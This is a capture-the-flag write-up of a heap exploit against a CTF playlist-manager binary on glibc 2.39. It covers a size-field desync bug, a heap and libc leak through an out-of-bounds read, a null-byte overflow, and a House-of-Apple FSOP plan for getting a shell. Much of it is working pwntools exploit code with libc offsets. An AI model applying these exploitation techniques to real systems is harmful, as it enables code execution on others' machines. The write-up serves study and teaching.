# DSA Assignment — Pwn Writeup (BKISC CTF 2026)

> Target: `ubuntu:24.04` (glibc 2.39), socat-wrapped `chall` on tcp/5000.
> Protections: **Full RELRO, Canary, NX, PIE, FORTIFY** — GOT is read-only and the classic `__malloc_hook/__free_hook` are gone, so the goal is a heap exploit ending in **FSOP / House-of-Apple** on the heap-resident `FILE` that the program itself `fclose()`-es at exit.
>
> No public writeup exists; the analysis below was produced by reverse-engineering the supplied binary.

## 0. Files / how to run

```
/oss/.../attachment/pwn_dsa-assignment.zip  -> Dockerfile, src/chall, src/entrypoint.sh
entrypoint.sh: echo "<FLAG>" > /opt/chal/flag.txt ; socat tcp:5000,fork EXEC:./chall
```
The binary never opens `flag.txt` itself, so **RCE (a shell) is required** to `cat /opt/chal/flag.txt`. Flag value is redacted (`***REDACTED***`) throughout this document.

## 1. Program structure (reverse-engineered)

It is a C++ "Playlist manager" built on a custom doubly-linked list. The interesting part is a global "mix" buffer + a FILE "stream device" that are shared between several menu actions.

### 1.1 Classes / heap objects

`Song` (size **0x90**, allocated with `operator new(0x90)`):
| off | field |
|----|-------|
| 0x00 | int  id        (`getID`) |
| 0x08 | std::string title  (SSO buf @ +0x18) |
| 0x28 | std::string artist |
| 0x48 | std::string album  |
| 0x68 | int duration    (`getDuration`) |
| 0x6c | int score      (`getScore`) |
| 0x70 | std::string url    (SSO buf @ +0x80) |

Linked-list **node** (size **0x18**, `operator new(0x18)`): `+0x00 Song* data | +0x08 Node* next | +0x10 Node* prev`.

`Playlist` object (on the stack of `main`):
| off | field |
|----|-------|
| 0x00 | std::string name (SSO buf @ +0x10) |
| 0x20 | Node* head |
| 0x28 | Node* tail |
| 0x30 | int  count        (used by `empty()`, `removeSong`/`getSong` bound checks) |
| 0x38 | Node* current    ("now playing" iterator) |
| 0x40 | int  size        (`getSize()` — kept in lock-step with `count`) |
| 0x44 | int  currentIdx  |

### 1.2 The global `g_mix` buffer + `g_stream` FILE (the vulnerable state)

In `.bss`, around `0x91e0` (offsets from binary base):
```
0x91c0  g_zeroStream   (u8)   0 -> stream device = /dev/null, 1 -> /dev/zero
0x91c8  g_stream       (FILE*) opened by refreshStream() with "rb+"
0x91e0  g_mix+0x00  CAP     -- bound used by option 10's check
0x91e8  g_mix+0x08  BUFSIZE  -- real calloc size, used by option 2's memset/memcpy
0x91f0  g_mix+0x10  OFF      -- read offset (set to a song's duration by option 5)
0x91f8  g_mix+0x18  LEN      -- read/dump length (set by option 9 / switch / option 11)
0x9200  g_mix+0x20  bufPtr   -- pointer to the calloc(1, CAP_real) buffer
```
`refreshStream()` does `fopen("/dev/zero" if g_zeroStream else "/dev/null", "rb+")` and stores the resulting heap-allocated `FILE` in `g_stream`. **Because `option 11` calloc's the buffer first and then calls `refreshStream()`, the `g_stream` FILE object is allocated immediately after the buffer on the heap** — it is therefore reachable by the out-of-bounds read below.

### 1.3 Menu / dispatch (jump table @ 0x63d4, options 0–12)

| opt | handler | what it does (relevant parts) |
|----|---------|--------------------------------|
| 1 | 0x38e0 | **switch playlist**. Toggles `g_zeroStream` (A→B ⇒ 1 ⇒ /dev/zero; B→A ⇒ 0 ⇒ /dev/null), sets `OFF=0`, sets `LEN = min(CAP,0x20)`, calls `refreshStream`. |
| 2 | 0x35d8 | **add song**. Builds a `Song`, links a node, then: `memset(bufPtr,0,BUFSIZE)`; `m=min(BUFSIZE,url.len,LEN)`; `memcpy(bufPtr,url,m)`; `fwrite(bufPtr,1,m,g_stream)`. (Bounded by **BUFSIZE**.) |
| 5 | 0x33d0 | **show song by index**: sets `OFF = getSong(idx)->duration` (sign-extended int). |
| 9 | 0x3108 | **compare** with the other playlist; if `window>0` sets `LEN = window` (sign-extended). |
| 10 | 0x2fd0 | **play random**: `if (CAP>=OFF && CAP>=OFF+LEN) fread(bufPtr+OFF,1,LEN,g_stream)` then prints `bufPtr[OFF..OFF+LEN-1]` as `%02x `. (Bound checked against **CAP**, not BUFSIZE!) |
| 11 | 0x2ef8 | **play approximate**: reads `step`; sets `CAP=step` *before* the `step<=0x400` check; if `1<=step<=0x400` it calloc's `bufPtr=calloc(step,1)`, sets `BUFSIZE=step`, `OFF=0`, `LEN=min(step,0x20)`, refreshStream. **If `step>0x400` it skips the calloc but CAP is already set to `step`**. |
| 0 | 0x39a0 | **exit**: `fclose(g_stream)`, `free(bufPtr)`, destroys the two Playlists (freeing every `Song`/node/string). ← the FSOP trigger |

## 2. The vulnerability

`option 11` writes `g_mix+0x00 (CAP) = step` **before** testing `step > 0x400`, then bails out without calloc'ing a new buffer (so `bufPtr`, `BUFSIZE` and `LEN` keep their old, small values). Two independent size fields therefore desync:

* `CAP`  (`g_mix+0x00`) — the bound `option 10` checks against — can be inflated to up to `2^31-1`.
* `BUFSIZE` (`g_mix+0x08`) — the real size of the allocated buffer — stays small (the previous valid `step`).

`option 10` then runs `fread(bufPtr+OFF,1,LEN,g_stream)` and prints `LEN` bytes, gated only by `CAP`. With `CAP` inflated and `LEN` (re)set larger than `BUFSIZE` (via `option 9` or simply via a `switch`, which sets `LEN=min(CAP,0x20)=0x20`), `option 10` reads/writes **past the real buffer**.

This gives two primitives:

* **Out-of-bounds READ (info leak)** — with `g_zeroStream=0` (`/dev/null`), `fread` returns 0 bytes (EOF) so the buffer is untouched; the `%02x` dump then prints `LEN` bytes of live heap data starting at `bufPtr`.
* **Null-overflow WRITE** — with `g_zeroStream=1` (`/dev/zero`), `fread` fills `bufPtr[OFF..OFF+LEN-1]` with zero bytes, smashing `LEN-BUFSIZE` bytes past the buffer.

Both were verified against the live binary.

## 3. Reliable leak (heap base + libc base) — verified

Layout produced by `option 11` (calloc 16 → `0x20` chunk) immediately followed by `refreshStream` (fopen → a `0x1e0`-chunk FILE on the heap):

```
bufPtr  [ 16 B buffer ][ 0x1e1 chunk header ][ g_stream FILE object ............ ]
+0x00   +0x10            +0x20            +0x88 +0xf8 ...
```

Recipe (pwntools, `recv` helpers omitted):
```python
p.sendline(b'11'); p.recvuntil(b'Enter step:'); p.sendline(b'16')     # buf=16, /dev/null
p.sendline(b'11'); p.sendline(b'1280')                               # CAP=1280 (>0x400) no realloc
p.sendline(b'1')  # A->B (/dev/zero)
# (put >=1 song in B here so option 9 will run)
p.sendline(b'1')  # B->A (/dev/null, LEN=min(1280,0x20)=0x20)
p.sendline(b'9'); p.sendline(b'256')                                 # LEN=256 (on A vs B)
p.sendline(b'10'); p.sendline(b'0')                                  # /dev/null: dump 256 bytes
dump = bytes.fromhex(line.replace(b' ',b'').decode())               # 256 bytes
```
Reading the dump:
* `dump+0x18` → next chunk **size** (heap sanity).
* `dump+0x28..0x60` → the FILE's read/write pointers, all equal to a **heap address** (the FILE's `_IO_buf_base`). → heap base.
* `dump+0x88` → FILE `_chain` = `&_IO_2_1_stderr_`  (libc).
* `dump+0xf8` → FILE **vtable** = `_IO_file_jumps`   (libc).

With the libc shipped on `ubuntu:24.04` (glibc 2.39):
```
_IO_file_jumps = libc+0x1e4030
_IO_wfile_jumps= libc+0x1e4228
_IO_2_1_stderr_= libc+0x1e64e0
_IO_list_all   = libc+0x1e64c0
system         = libc+0x53110
```
so `libc_base = vtable_leak - 0x1e4030`  (confirmed page-aligned).

## 4. Write primitive (null-overflow) — verified

End the menu **on playlist B** (a single `option 1` from A) so that `g_zeroStream=1` and `refreshStream` reopens `/dev/zero`; `LEN` is `min(CAP,0x20)=0x20`. With `bufPtr` only 16 bytes wide, `option 10` now writes **32 zero bytes**, i.e. a 16-byte null overflow right into the chunk header / FILE fields that follow the buffer. Setting `LEN` bigger with `option 9` (while staying on B, comparing against A) extends the zeroed region.

```python
p.sendline(b'11'); p.sendline(b'16')          # buf=16
p.sendline(b'11'); p.sendline(b'1280')        # CAP=1280
p.sendline(b'1')                              # A->B : g_zeroStream=1 (/dev/zero), LEN=0x20
# optional: p.sendline(b'9'); p.sendline(str(want).encode())  # to enlarge LEN (B vs A)
p.sendline(b'10'); p.sendline(b'0')           # fread(/dev/zero) -> write LEN zero bytes
```
The program survives this (verified) — the overflow hits heap metadata / the adjacent `FILE` instead of crashing immediately.

## 5. Getting a shell (exploit strategy)

You now have **heap base, libc base, and a heap null-overflow that reaches the `g_stream` FILE**. The cleanest finish on glibc 2.39 is **House-of-Apple / FSOP on `g_stream`**, because `option 0` calls `fclose(g_stream)` for you. A controlled (non-zero) write is required to forge the fake FILE; obtain it by turning the null-overflow into a tcache-poisoning / chunk-overlap, then spraying controlled bytes through the `Song` string buffers (every long field you type in `option 2` is `malloc`'d and `memcpy`'d with your input).

Suggested chain:

1. **Leak** heap + libc as in §3.
2. **Null-overflow** to zero the size field of an adjacent live `0x20` chunk (a Playlist node) so that the next `option 3`/`option 12` free puts it into a wrong bin, creating an **overlapping allocation**. (Playlist nodes are `0x18`→`0x20` chunks, the same size class as `bufPtr`, which makes grooming convenient.)
3. Through the overlap, get a `malloc` that returns a chunk **aliasing the `g_stream` FILE object**. Use the long string fields of `option 2` (`url` is the most convenient — `option 2` memcpy's it straight into the heap) to write the forged FILE body:
   * `_flags = 0xfbad2887` (or `0` to reach `_IO_wfile_overflow`),
   * `_wide_data` → a controlled `wchar_t` struct whose `_IO_write_ptr/_IO_write_base` make `(_IO_write_ptr - _IO_write_base) / sizeof(wchar_t) != 0`,
   * `_wide_data->_wide_vtable` → `_IO_wfile_jumps + 0x68` (so the slot called is `_IO_wfile_overflow`'s successor) or to a fake wide-vtable whose `__doallocate` slot points to `system`,
   * place `"/bin/sh\x00"` at the address the vtable slot receives as `rdi`.
4. **`option 0` → `fclose(g_stream)`** triggers the wide-vtable dispatch → `system("/bin/sh")`.
5. `cat /opt/chal/flag.txt` → `***REDACTED***`.

> The exact size/offsets of the overlap depend on heap layout; run locally under `gdb`/`pwntools gdb` and align with `heap`/`vis`. The leak (§3) and the null-overflow (§4) are the non-trivial, bug-specific parts and are both fully working above; the FSOP forging is mechanical once a controlled write into the `g_stream` FILE is obtained.

## 6. Minimal pwntools skeleton

```python
from pwn import *
context.arch='amd64'
elf  = ELF('./chall')
libc = ELF('/usr/lib/x86_64-linux-gnu/libc.so.6')   # ubuntu 24.04, glibc 2.39

def opt(p,n): p.sendline(str(n).encode())
def menu(p): p.recvuntil(b'Choose an option:')
def add(p, i, url, dur=1):
    opt(p,2); p.recvuntil(b'Song ID:');   p.sendline(str(i).encode())
    for pr in (b'Title:',b'Artist:',b'Album:'): p.recvuntil(pr); p.sendline(b'A')
    p.recvuntil(b'Duration:'); p.sendline(str(dur).encode())
    p.recvuntil(b'Score:');    p.sendline(b'1')
    p.recvuntil(b'URL:');      p.sendline(url)
    p.recvuntil(b'Song added to'); p.recvline(); menu(p)

p = remote('target', 5000)           # or process('./chall')
menu(p)

# ---- leak (heap + libc) ----
opt(p,11); p.recvuntil(b'step:'); p.sendline(b'16')   # buf=16, FILE adjacent
opt(p,11); p.recvuntil(b'step:'); p.sendline(b'1280')  # CAP=1280 inflated
opt(p,1); p.recvuntil(b'Switched'); p.recvline(); menu(p)   # A->B (/dev/zero)
add(p,1,b'B')                                         # song in B for option 9
opt(p,1); p.recvuntil(b'Switched'); p.recvline(); menu(p)   # B->A (/dev/null, LEN=0x20)
opt(p,9); p.recvuntil(b'window:'); p.sendline(b'256')  # LEN=256
p.recvuntil(b'is'); p.recvline(); menu(p)
opt(p,10); p.recvuntil(b'start index:'); p.sendline(b'0')
line = p.recvuntil(b'\nRandom play order').split(b'\n')[0]
d = bytes.fromhex(line.replace(b' ',b'').decode())
heap_leak = u64(d[0x28:0x30])                          # FILE _IO_read_ptr
vtable     = u64(d[0xf8:0x100])                        # FILE -> vtable (_IO_file_jumps)
libc.address = vtable - libc.symbols['_IO_file_jumps']
log.info('libc = %#x  heap-ptr = %#x', libc.address, heap_leak)

# ---- write (null-overflow) ----
opt(p,1); p.recvuntil(b'Switched'); p.recvline(); menu(p)   # A->B (/dev/zero)
# optional: opt(p,9); ... to enlarge LEN
opt(p,10); p.recvuntil(b'start index:'); p.sendline(b'0')
p.recvuntil(b'Random play order'); p.recvline(); menu(p)
# ... overlap + FSOP forging of *g_stream* (see §5) ...

# ---- trigger ----
opt(p,0)                          # fclose(g_stream) -> fake wide vtable -> system("/bin/sh")
p.sendline(b'cat /opt/chal/flag.txt')
print(p.recvline())
```

## 7. TL;DR for the solver

* Bug: `option 11` sets `CAP` even when `step>0x400` but skips the reallocation, so `CAP` (the bound `option 10` checks) and `BUFSIZE` (the real buffer) desync.
* Leak: inflate `CAP`, set `LEN>BUFSIZE` (via `option 9` or a `switch`), then `option 10` with `/dev/null` dumps live heap → leaks **heap** + **libc** (`g_stream` FILE's vtable at dump+0xf8 = `_IO_file_jumps`).
* Write: same setup but end on playlist B (`/dev/zero`) so `option 10`'s `fread` **null-overflows** past the buffer into the adjacent heap / `g_stream` FILE.
* Shell: convert the null-overflow into a controlled chunk overlap, forge the heap-resident `g_stream` FILE (House-of-Apple), then `option 0`'s `fclose(g_stream)` gives `system("/bin/sh")`; `cat /opt/chal/flag.txt` → `***REDACTED***`.